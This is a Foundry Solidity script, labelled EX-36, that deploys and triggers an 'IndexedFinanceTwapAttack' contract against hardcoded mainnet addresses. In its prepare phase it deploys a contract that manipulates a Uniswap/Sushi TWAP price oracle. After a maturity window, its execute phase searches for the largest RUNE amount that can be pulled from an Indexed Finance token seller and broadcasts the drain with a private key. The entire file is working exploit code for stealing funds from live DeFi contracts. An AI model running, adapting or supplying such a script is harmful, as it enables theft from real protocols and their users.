// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/Interfaces.sol";
import "../src/IndexedFinanceTwapAttack.sol";

/// @title EX-36 broadcast script
/// @notice Env required:
///   PRIVATE_KEY (never commit; read by forge), PHASE=prepare|execute
/// Optional:
///   WUNI_WEI (default 11000000000000000 = 0.011 WETH; see README sizing table)
///   ATTACKER_CONTRACT (required for execute; printed by prepare)
///   AMOUNT_OUT_RGT (optional; if unset the script binary-searches calcOutGivenIn)
///   MAX_TOTAL_WEI (capital cap for prepare; default 1 ether)
///   SIMULATE_ONLY=1 for a funded local dry-run only (run.sh sets this in dry-run)
contract IndexedFinanceTwapScript is Script {
    address constant RUNE = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;
    address constant RGT  = 0xD291E7a03283640FDc51b121aC401383A46cC623;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant UNI_FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address constant SELLER = 0xBe54f877a0B4B85c01456af1ec95426C70925334;
    address constant SUSHI_RGT_PAIR = 0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        string memory phase = vm.envString("PHASE");
        bool sim = vm.envOr("SIMULATE_ONLY", false);

        if (keccak256(bytes(phase)) == keccak256(bytes("prepare"))) {
            uint256 wUni = vm.envOr("WUNI_WEI", uint256(11_000_000_000_000_000));
            uint256 maxTotal = vm.envOr("MAX_TOTAL_WEI", uint256(1 ether));
            address uniPair = IUniswapV2Factory(UNI_FACTORY).getPair(RGT, WETH);
            require(uniPair != address(0), "no UNI RGT/WETH pair");
            uint256 uniWeth = _wethReserve(uniPair);
            uint256 sushiWeth = _wethReserve(SUSHI_RGT_PAIR);
            uint256 wSushi = wUni * sushiWeth / uniWeth;
            uint256 total = wUni + wSushi + 1e12;
            require(total <= maxTotal, "TOTAL ABOVE MAX_TOTAL_WEI");
            require(IIndexedOracle(0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A).canUpdatePrice(RUNE), "RUNE ORACLE NOT UPDATABLE");
            require(IIndexedOracle(0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A).canUpdatePrice(RGT), "RGT ORACLE NOT UPDATABLE");

            if (sim) {
                vm.deal(vm.addr(pk), 100 ether);
            }
            vm.startBroadcast(pk);
            IndexedFinanceTwapAttack attack = new IndexedFinanceTwapAttack{value: total}(wUni);
            vm.stopBroadcast();
            console2.log("PHASE prepare");
            console2.log("ATTACKER_CONTRACT", address(attack));
            console2.log("preparedAt", attack.preparedAt());
            console2.log("wUniSpent", wUni);
            console2.log("wSushiSpent", wSushi);
            console2.log("totalCapitalWei", total);
        } else if (keccak256(bytes(phase)) == keccak256(bytes("execute"))) {
            address attackAddr = vm.envAddress("ATTACKER_CONTRACT");
            require(attackAddr.code.length > 0, "ATTACKER_CONTRACT has no code");
            uint256 preparedAt = IndexedFinanceTwapAttack(payable(attackAddr)).preparedAt();
            require(block.timestamp >= preparedAt + 1200, "TWAP_NOT_MATURE: wait at least 1200s after preparedAt");
            require(block.timestamp <= preparedAt + 172800, "TWAP_EXPIRED: observation older than 2 days");

            uint256 amountOutRgt = vm.envOr("AMOUNT_OUT_RGT", uint256(0));
            if (amountOutRgt == 0) {
                amountOutRgt = _findAmountOut(attackAddr);
            }
            require(amountOutRgt > 0, "could not derive D (oracle not usable)");
            console2.log("PHASE execute");
            console2.log("ATTACKER_CONTRACT", attackAddr);
            console2.log("preparedAt", preparedAt);
            console2.log("elapsed", block.timestamp - preparedAt);
            console2.log("amountOutRgt", amountOutRgt);

            if (sim) {
                vm.deal(vm.addr(pk), 1 ether);
            }
            vm.startBroadcast(pk);
            IndexedFinanceTwapAttack(payable(attackAddr)).execute(amountOutRgt);
            vm.stopBroadcast();
        } else {
            revert("PHASE must be prepare or execute");
        }
    }

    function _wethReserve(address pair) internal view returns (uint256) {
        address t0 = IUniswapV2Pair(pair).token0();
        (uint112 r0, uint112 r1, ) = IUniswapV2Pair(pair).getReserves();
        return t0 == WETH ? uint256(r0) : uint256(r1);
    }

    function _tryCalc(uint256 d) internal view returns (uint256 out, bool ok) {
        try IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, d) returns (uint256 v) {
            return (v, true);
        } catch {
            return (0, false);
        }
    }

    function _findAmountOut(address attackAddr) internal view returns (uint256) {
        uint256 sellerBal = IERC20(RUNE).balanceOf(SELLER);
        if (sellerBal <= 1) return 0;
        uint256 target = sellerBal - 1;
        uint256 rgtBal = IERC20(RGT).balanceOf(attackAddr);
        uint256 hi = rgtBal * 10000 / 10500; // need 1.05*D <= RGT held
        if (hi > 1e24) hi = 1e24;
        uint256 lo = 0;
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            (uint256 m, bool ok) = _tryCalc(mid);
            if (ok && m <= target) lo = mid; else hi = mid - 1;
        }
        return lo;
    }
}
